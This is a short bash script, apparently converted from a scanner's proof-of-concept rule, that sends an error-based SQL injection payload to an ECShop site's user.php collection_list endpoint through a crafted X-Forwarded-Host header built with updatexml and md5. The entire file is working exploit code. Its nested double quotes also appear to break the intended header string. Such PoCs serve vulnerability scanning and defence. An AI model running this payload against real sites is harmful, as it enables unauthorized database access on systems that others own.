#!/bin/bash
# Converted from pocs\ecshop-collection-list-sqli.yml

r1=$(( $RANDOM % (99999 - 10000) + 10000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/user.php?act=collection_list" "X-Forwarded-Host:45ea207d7a2b68c49582d2d22adf953apay_log|s:55:"1' and updatexml(1,insert(md5($r1),1,1,0x7e),1) and '";|45ea207d7a2b68c49582d2d22adf953a"
